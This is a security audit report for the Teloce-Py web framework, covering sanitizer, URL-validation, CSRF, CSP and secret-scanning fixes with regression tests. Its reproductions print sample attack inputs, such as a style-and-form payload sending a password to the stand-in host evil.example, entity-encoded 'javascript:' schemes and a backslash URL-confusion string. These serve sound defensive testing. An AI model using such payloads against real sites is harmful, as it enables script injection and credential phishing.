# Security audit

Scope: Teloce-Py at baseline commit `5c7a49f083ff4a2ab56fa3a4531c1067249a80a4`
(`main`), reviewed on branch `feat/security-hardening`. This audit covers the
compiler/runtime security boundary, generated build artifacts and Python server
helpers. It is not a penetration test of any deployed application.

## Method

1. Read the compiler pipeline (`src/teloce/compiler/`), runtime modules
   (`src/teloce/runtime/`), builder (`src/teloce/build/builder.py`), network
   client (`src/teloce/runtime/network.js`) and server document helpers.
2. Ran the baseline test suite and Node runtime tests (with `npm ci`).
3. Reproduced sanitizer and URL-validation behavior in Node/jsdom against the
   baseline implementation (`git show 5c7a49f:src/teloce/runtime/...`).
4. Added regression tests first/alongside each correction and reran the full
   suite.

Baseline pytest: `740 passed, 221 skipped, 1 failed`
(`tests/integration/test_dev_overlay.py::test_dev_keeps_serving_and_reports_a_project_that_is_broken_at_startup`,
pre-existing/environmental). Baseline `npm run test:runtime`: 159 passed.
Baseline `npm run typecheck` already reported one pre-existing error at
`tests/types/runtime-contracts.js:60` (unused `@ts-expect-error`).

## Findings

### SEC-01 — Deny-list sanitizer allowed active elements (High)

- **Location (baseline):** `src/teloce/runtime/compiled.js` (`sanitizeHtml`),
  `src/teloce/runtime/standalone.js` (`sanitizeHtml`),
  `src/teloce/compiler/generator.py` (`_INLINE_SECURE_RUNTIME_JS` predecessor).
- **Description:** The baseline sanitizer removed a short deny list
  (`script`, `iframe`, `object`, `embed`, `link`, `meta`, `base` in compiled;
  similar in standalone) and stripped `on*` attributes and dangerous URL
  schemes. It left `<style>`, `<form>`, `<input>`, `<button>`, `<select>`,
  `<template>`, `<svg>` animation elements, `<foreignObject>`, `<use>`,
  `<math>` and other active/embedded elements intact. `<style>` alone can
  restyle/exfiltrate or overlay UI; forms enable credential phishing; SVG
  animation/`foreignObject`/`use` reopen script vectors; unknown attributes such
  as `style` were unrestricted.
- **Reproduction (baseline):** in Node with jsdom, calling the baseline
  `sanitizeHtml('<style>body{background:url(https://evil.example/x)}</style><form action="https://evil.example"><input name="password"></form>')`
  returned the `<style>` and `<form>` markup. The new test
  `tests/runtime/secure.test.mjs` ("sanitize strips scripts, styles, forms,
  frames and event handlers") asserts they are removed.
- **Severity:** High (stored/reflected XSS and credential-phishing surface for
  any `v-html` sink).
- **Correction:** Replaced all three sanitizers with a conservative element and
  attribute allowlist (`src/teloce/runtime/secure.js` `sanitize`,
  `compiled.js` imports it, `standalone.js` and the inline generator runtime
  embed the same allowlist). Dangerous elements are removed, unknown elements
  unwrapped, attributes restricted to the allowlist (plus `aria-*`/`data-*`),
  `style` removed unless `allowStyle` and CSS denylist pass, comments removed,
  and `_blank` links receive `rel="noopener noreferrer"`.
- **Regression tests:** `tests/runtime/secure.test.mjs` (sanitizer suites),
  `tests/runtime/compiled.test.mjs`, `tests/runtime/standalone.test.mjs`,
  `tests/generated/components.test.mjs`.

### SEC-02 — URL scheme validation missed obfuscation and protocol-relative URLs (High)

- **Location (baseline):** `isDangerousUrl` in `compiled.js`, the inline
  sanitizer in `generator.py`, and `standalone.js`'s `sanitizeHtml`.
- **Description:** The baseline checks used prefix regexes after limited
  whitespace/control stripping. They did not decode HTML entities
  (`&#106;avascript:`), did not reject all C0 controls/backslashes, and allowed
  protocol-relative URLs (`//evil.example/x`) because only explicit schemes were
  checked. The standalone URL attribute list omitted `xlink:href`, `poster`,
  `background`, `cite` and `data`.
- **Reproduction (baseline):** `isDangerousUrl('//evil.example/x')` returned
  false; entity-encoded schemes were not decoded. New tests in
  `tests/runtime/secure.test.mjs` cover `//evil.example`, `java\tscript:`,
  `&#106;avascript:`, `&amp;#106;avascript:`, backslashes and `srcset`.
- **Severity:** High (link/attribute injection to script or attacker origin).
- **Correction:** `safeUrl` in `src/teloce/runtime/secure.js` decodes numeric
  and named entities up to two passes (including `&amp;`), rejects control
  characters and backslashes, rejects protocol-relative URLs unless
  `allowProtocolRelative` with an allowed origin, validates `srcset` candidates,
  and enforces `allowedOrigins` by parsed origin. Python `_is_dangerous_url`
  (`src/teloce/security/urls.py`) mirrors the policy. The compiled runtime URL
  guard now covers `poster`, `background` and `cite` in addition to `href`,
  `src`, `action`, `formaction`, `xlink:href`.
- **Regression tests:** `tests/runtime/secure.test.mjs` ("safeUrl rejects...",
  "safeUrl options...", "sanitize blocks encoded URL schemes..."),
  `tests/runtime/compiled.test.mjs`, `tests/security/test_security_helpers.py::TestSafeNextUrl`.

### SEC-03 — `safeUrl` accepted backslashes in absolute URLs and double-encoded schemes (Medium)

- **Location:** `src/teloce/runtime/secure.js` (`safeUrl`,
  `decodeSchemeEntities`), `src/teloce/compiler/security.py` (`_decode_basic`),
  `src/teloce/security/urls.py` (`_decode_entities`).
- **Description:** During implementation review, the backslash rejection was
  initially only in the relative-URL branch, so
  `https://example.com\@evil.example/` was accepted. The entity decoder did not
  map `&amp;`, so `&amp;#106;avascript:` survived one pass.
- **Reproduction:** `node --test tests/runtime/secure.test.mjs` includes both
  payloads in the rejection matrix; the Python redirect test includes
  `&amp;#106;avascript:alert(1)`.
- **Severity:** Medium.
- **Correction:** Reject backslashes for every URL form before scheme handling;
  add `amp` to entity decoding and iterate twice; Python `_decode_entities`
  applies `html.unescape` inside the two-pass loop.
- **Regression tests:** `tests/runtime/secure.test.mjs` (safeUrl rejection
  matrix), `tests/security/test_security_helpers.py::TestSafeNextUrl`.

### SEC-04 — No compiler diagnostics for dynamic URL bindings (Medium)

- **Location (baseline):** `src/teloce/compiler/compiler.py` (no security
  analysis step).
- **Description:** Templates could bind `:href="untrusted"` with no diagnostic;
  runtime guard existed but developers had no build-time feedback, and
  `safeUrl`/`safeRedirect` did not exist as reusable helpers.
- **Correction:** Added `S1002` template/HTML/script analysis in
  `src/teloce/compiler/security.py`; dynamic URL bindings are flagged unless
  wrapped in `safeUrl()`/`safeRedirect()` imported from `teloce/secure`.
- **Regression tests:** `tests/security/test_security_compiler.py::TestHtmlAndUrls::test_dynamic_url_bindings_require_safe_url`,
  `test_static_dangerous_urls_are_flagged`.

### SEC-05 — No build-time security diagnostics or strict mode (Medium)

- **Location (baseline):** compiler had only syntax/feature warnings
  (`W1001`, `W2001`, `W2002`, `W3001`, `W1002`).
- **Description:** `v-html`, inline `<script>`/`on*`, `eval`,
  `document.write`, wildcard `postMessage`, `localStorage` credentials,
  dynamic redirects, prototype access, unsandboxed iframes and external
  resources without SRI were not reported.
- **Correction:** Added `S1001`–`S1010` diagnostics, `SecurityConfig`,
  suppressions (`src/teloce/security/suppressions.py`), strict mode
  (`security.strict`, `--strict-security`), `[Teloce StrictMode]` dev prefix and
  `result["security"]`. `_blank` external/dynamic links receive `rel` tokens
  automatically (`apply_security_transformations`).
- **Regression tests:** `tests/security/test_security_compiler.py` (all rule
  classes, suppressions, strict mode, dev prefix),
  `tests/security/test_security_build.py::TestStrictSecurityBuild`.

### SEC-06 — CSRF helpers existed only in browser client (Medium)

- **Location:** `src/teloce/runtime/network.js` had `csrf` config
  (`isTrustedTarget`, unsafe methods, header injection) and tests; there were
  no Python server helpers.
- **Correction:** Added `src/teloce/security/csrf.py` (`csrf_token`,
  `verify_csrf`, `extract_csrf_token`, `validate_csrf`, `csrf_cookie_settings`)
  with constant-time comparison, header/form/cookie extraction, double-submit
  fallback and SameSite/Secure validation. Documented framework wiring in
  `docs/security/csrf.md`.
- **Regression tests:** `tests/security/test_security_helpers.py::TestCsrf`;
  existing `tests/runtime/network.test.mjs` covers browser behavior.

### SEC-07 — No open-redirect validation helper (Medium)

- **Location (baseline):** none in `src/teloce/`.
- **Correction:** Added browser `safeRedirect` in `teloce/secure` and server
  `safe_next_url` in `src/teloce/security/urls.py`; both reject scheme,
  protocol-relative, backslash, control-character and encoded-slash tricks and
  restrict absolute URLs to same-origin or explicit allowlists.
- **Regression tests:** `tests/runtime/secure.test.mjs` ("safeRedirect..."),
  `tests/security/test_security_helpers.py::TestSafeNextUrl`.

### SEC-08 — No CSP, SRI or security header generation (Medium)

- **Location (baseline):** builder emitted only `manifest.json` with truncated
  SHA-256 hashes; no `_headers`, CSP artifact or SRI metadata.
- **Correction:** Added `src/teloce/security/csp.py`, `headers.py`,
  `report.py`; builder `--security-report` writes `security-report.json`,
  `_headers`, `security/csp.json` and adds SHA-384 integrity to
  `manifest.json`. `'unsafe-eval'` is refused, nonces validated, inline
  script/style hashes collected, and limitations recorded with `verified:
  false`.
- **Regression tests:** `tests/security/test_security_helpers.py::TestCspAndIntegrity`,
  `tests/security/test_security_build.py::TestSecurityReportBuild`.

### SEC-09 — No secret scanner (Medium)

- **Location (baseline):** none.
- **Correction:** Added `src/teloce/security/secrets.py` with built-in and
  configurable patterns, placeholder filtering, redaction, inline/config
  suppressions, project scanning with ignored directories, and report output.
  Added `S1005` compiler diagnostic.
- **Regression tests:** `tests/security/test_security_helpers.py::TestSecretScanner`,
  `tests/security/test_security_build.py::TestSecurityReportBuild::test_secret_findings_are_reported_redacted`.

### SEC-10 — Embed resize script posted to wildcard origin (Low/Medium)

- **Location:** `src/teloce/build/builder.py` (`_write_dev_entrypoint`).
- **Description:** The embed snippet called
  `parent.postMessage({type:"teloce:embed-resize",...}, "*")`, disclosing embed
  size events to any parent window and modeling unsafe wildcard `postMessage`.
- **Correction:** Derive `targetOrigin` from `document.referrer` (fallback
  `location.origin`) and pass it explicitly. If a cross-origin embed suppresses
  the referrer, resize messages will not be delivered to the parent (safe
  degradation) and a host can supply its own sizing script.
- **Regression tests:** `tests/security/test_security_build.py::TestStrictSecurityBuild::test_embed_script_uses_explicit_postmessage_origin`.

### SEC-11 — Suppressions lacked audit requirements (Low)

- **Correction:** `parse_suppressions` only accepts `S####`/`*` codes with a
  non-empty reason; bare `teloce-ignore` is ignored. Used suppressions are
  reported in compiler results and the build report.
- **Regression tests:** `tests/security/test_security_helpers.py::TestSuppressions`,
  `tests/security/test_security_compiler.py::TestSuppressionsAndStrictMode`.

### SEC-12 — Compiled sanitizer fallback returned `outerHTML` of first child (Low)

- **Location (baseline):** `compiled.js` `sanitizeHtml` ended with
  `node.innerHTML || node.content?.firstChild?.outerHTML || ""`.
- **Description:** The fallback was unnecessary and could return only the first
  child's markup when `innerHTML` was empty, producing surprising partial output.
- **Correction:** `sanitizeHtml` now returns the sanitizer's serialized
  `template.innerHTML` directly.
- **Regression tests:** `tests/runtime/compiled.test.mjs`, `tests/generated/components.test.mjs`.

## Verified baseline protections

- Safe expression evaluator blocks prototype-sensitive paths and does not use
  `eval`/`Function`; existing tests
  (`tests/integration/test_generator_runtime_hardening.py`,
  `tests/runtime/compiled.test.mjs`, `tests/runtime/standalone.test.mjs`) pass.
- `HttpClient` CSRF attaches tokens only to unsafe methods and trusted
  same-origin/baseURL targets (`tests/runtime/network.test.mjs`).
- Template interpolation escapes values; attribute emission uses
  `html.escape(quote=True)`.
- The standalone runtime defaults `unsafeEval: false` and `allowRawHtml: false`
  and keeps the `allowRawHtml` opt-in documented as unsafe.

## Residual risks

- The sanitizer is DOM-based and allowlist-driven; it is not a full HTML5
  sanitizer and cannot neutralize content-level phishing or all CSS/layout
  attacks.
- `trusted()` intentionally bypasses sanitization; a mistaken reason is a
  developer-introduced XSS.
- `S1001` does not track variable provenance (`const x = sanitize(...)` then
  `v-html="x"` still warns); this is conservative but noisy.
- Script analysis is tree-sitter/pattern-based, not full taint analysis.
- Secret scanning is regex-based and cannot prove absence of secrets.
- Generated CSP is a recommendation (`verified: false`); deployments must test
  and may need `extra_origins`, nonces or `report_only`.
- SRI requires CORS for cross-origin resources and does not cover dynamic
  imports automatically.
- Server-side authentication/authorization and CSRF enforcement remain the
  application's responsibility.

## Test summary after changes

- `PYTEST_DISABLE_PLUGIN_AUTOLOAD=1 python -m pytest tests/security -q`:
  72 passed.
- `node --test tests/runtime/secure.test.mjs`: 14 passed.
- `npm run test:runtime`: 159 passed (including the new secure suite).
- Generated suites (`tests/generated/test_generated_javascript.py`): passed.
- Full pytest and compiled runtime audit were rerun; see final report for exact
  counts and the two pre-existing failures (`test_dev_overlay` baseline and the
  pre-existing typecheck directive noted above).
